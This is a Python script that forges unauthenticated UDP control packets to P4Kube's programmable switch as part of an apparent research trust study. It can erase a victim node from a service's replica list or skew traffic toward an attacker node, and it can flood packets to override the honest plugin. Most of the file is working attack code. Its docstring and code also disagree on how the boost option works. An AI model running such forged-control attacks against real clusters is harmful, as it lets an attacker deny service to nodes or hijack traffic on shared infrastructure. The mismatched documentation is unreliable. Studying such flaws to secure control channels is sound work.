#!/usr/bin/env python3
"""
forge_control_packet.py  —  Forged control-message attack on P4Kube (M3).

Attack 3 of the trust study. The honest path is: the kubectl plugin reads node
load, decides which backends are eligible, and sends the switch a UDP control
packet listing the replica IPs for each virtual service. The switch TRUSTS that
packet — there is no authentication on 10.0.0.1:7777. So a node that can reach
the switch can send its OWN packet and overwrite the replica list directly,
without going through the plugin or faking any CPU number.

This script builds a control packet in exactly the plugin's wire format and
sends it. Two manipulations are supported:

  --drop  VICTIM        build the replica list WITHOUT the victim node, so the
                        switch stops sending it any traffic (a node is "erased").
  --boost ATTACKER[:k]  list the attacker node k times (default 3) in the replica
                        list, so the switch sends it a larger share of traffic.

The plugin keeps re-sending the honest list every ~100 ms, so a single forged
packet is quickly overwritten. Use --flood SECONDS to resend continuously for a
while (the realistic attack: the compromised node spams the switch), or stop the
plugin first to show the effect in isolation.

Wire format (per virtual service), matching main.go send_control_packet():
    virtual_ip (4 bytes) | nodePort (2 bytes, big-endian)
    | num_replicas (2 bytes, big-endian) | replica_ip * num_replicas (4 bytes each)

The replica IPs are the per-node Calico addresses the plugin uses
(node annotation projectcalico.org/IPv4Address), one entry per backend pod,
excluding the master (10.0.0.2).

Run this on a node that can reach the switch at 10.0.0.1 (e.g. master, which also
has kubectl). Examples:

    # erase node9 from the service for 20 seconds
    python3 forge_control_packet.py --drop node9 --flood 20

    # give node9 3x its share for 20 seconds
    python3 forge_control_packet.py --boost node9:3 --flood 20

    # one-shot (will be overwritten by the plugin almost immediately)
    python3 forge_control_packet.py --drop node9
"""

import argparse
import ipaddress
import json
import socket
import struct
import subprocess
import sys
import time

SWITCH_ADDR = ("10.0.0.1", 7777)
MASTER_IP = "10.0.0.2"          # excluded from replica lists, like the plugin
DEFAULT_DEPLOY = "nginx"        # the app label of the backend deployment
MAX_REPLICAS = 10               # switch stores one block of 10 slots per service
                                # (replica_offset = (dpl-2)*10 in p4kube.p4);
                                # a longer list overruns the block and misroutes.


def _kubectl(args):
    out = subprocess.run(["kubectl"] + args, capture_output=True, text=True)
    if out.returncode != 0:
        sys.exit(f"kubectl {' '.join(args)} failed:\n{out.stderr.strip()}")
    return out.stdout


def node_calico_ip(node_name, cache={}):
    """Per-node Calico IP, exactly the value the plugin puts in the packet."""
    if not cache:
        raw = _kubectl(["get", "nodes", "-o", "json"])
        for item in json.loads(raw)["items"]:
            name = item["metadata"]["name"]
            ann = item["metadata"].get("annotations", {})
            ip = ann.get("projectcalico.org/IPv4Address", "")
            cache[name] = ip.split("/")[0] if ip else ""
    return cache.get(node_name, "")


def replicas_for(deploy):
    """
    Build the honest replica list the plugin would send for `deploy`:
    one (node_name, calico_ip) per running pod of that deployment, master excluded.
    Returns an ordered list of (node_name, ip) so manipulations can act on it.
    """
    raw = _kubectl([
        "get", "pods", "-l", f"app={deploy}",
        "--field-selector=status.phase=Running", "-o",
        "jsonpath={range .items[*]}{.spec.nodeName}{'\\n'}{end}",
    ])
    out = []
    for node in [l.strip() for l in raw.splitlines() if l.strip()]:
        ip = node_calico_ip(node)
        if ip and ip != MASTER_IP:
            out.append((node, ip))
    return out


def node_port(deploy):
    """NodePort for the deployment's NodePort service (what the plugin encodes)."""
    raw = _kubectl(["get", "svc", "-o", "json"])
    for svc in json.loads(raw)["items"]:
        sel = (svc["spec"].get("selector") or {})
        if sel.get("app") == deploy and svc["spec"].get("type") == "NodePort":
            return int(svc["spec"]["ports"][0]["nodePort"])
    sys.exit(f"no NodePort service found selecting app={deploy}")


def build_packet(virtual_ip, port, replica_ips):
    payload = ipaddress.IPv4Address(virtual_ip).packed
    payload += struct.pack(">H", port)
    payload += struct.pack(">H", len(replica_ips))
    for ip in replica_ips:
        payload += ipaddress.IPv4Address(ip).packed
    return payload


def main():
    ap = argparse.ArgumentParser(description="Forged P4Kube control-packet attack")
    ap.add_argument("--deploy", default=DEFAULT_DEPLOY,
                    help="backend deployment app label (default: nginx)")
    ap.add_argument("--virtual-ip", default=MASTER_IP,
                    help="virtual IP of the service (default: 10.0.0.2)")
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--drop", metavar="NODE",
                   help="erase NODE from the replica list (victim gets no traffic)")
    g.add_argument("--boost", metavar="NODE[:k]",
                   help="list NODE k extra times (default 3) to grab more traffic")
    ap.add_argument("--flood", type=float, default=0.0, metavar="SECONDS",
                    help="resend continuously for this many seconds "
                         "(0 = send once; the plugin overwrites a single packet)")
    ap.add_argument("--interval", type=float, default=0.05,
                    help="seconds between packets while flooding (default 0.05)")
    args = ap.parse_args()

    honest = replicas_for(args.deploy)
    if not honest:
        sys.exit(f"no running backends found for app={args.deploy}")
    port = node_port(args.deploy)

    ips = [ip for _, ip in honest]
    if args.drop:
        victim = args.drop
        ips = [ip for node, ip in honest if node != victim]
        if len(ips) == len(honest):
            print(f"warning: {victim} was not in the replica list; nothing erased")
        desc = f"erase {victim}: {len(honest)} -> {len(ips)} replicas"
    else:
        spec = args.boost.split(":")
        attacker = spec[0]
        k = int(spec[1]) if len(spec) > 1 else 2   # number of OTHER nodes to keep
        attacker_ips = [ip for node, ip in honest if node == attacker]
        if not attacker_ips:
            sys.exit(f"{attacker} has no running backend to boost")
        a_ip = attacker_ips[0]
        others = [ip for node, ip in honest if node != attacker]
        # Boost by SHRINKING the pool, not by duplicating. The forged list holds
        # the attacker plus only k other nodes, so the switch spreads traffic over
        # (k+1) backends and the attacker captures 1/(k+1) of it -- far above its
        # fair 1/N share. This uses distinct IPs and a short list, the same
        # mechanism as the erase attack, so it reliably takes effect (duplicating
        # an IP across slots does not reliably move traffic on this switch).
        kept_others = others[:k]
        ips = [a_ip] + kept_others
        share = 100.0 / len(ips)
        desc = (f"boost {attacker}: forged pool of {len(ips)} "
                f"({attacker} + {len(kept_others)} others) -> ~{share:.0f}% share")

    packet = build_packet(args.virtual_ip, port, ips)
    print(f"forged packet: vip={args.virtual_ip} port={port} | {desc}")
    print(f"payload = {len(packet)} bytes -> udp://{SWITCH_ADDR[0]}:{SWITCH_ADDR[1]}")

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    if args.flood <= 0:
        sock.sendto(packet, SWITCH_ADDR)
        print("sent 1 packet (the plugin will overwrite it on its next tick)")
    else:
        end = time.time() + args.flood
        n = 0
        while time.time() < end:
            sock.sendto(packet, SWITCH_ADDR)
            n += 1
            time.sleep(args.interval)
        print(f"flooded {n} packets over {args.flood:.0f}s")
    sock.close()


if __name__ == "__main__":
    main()
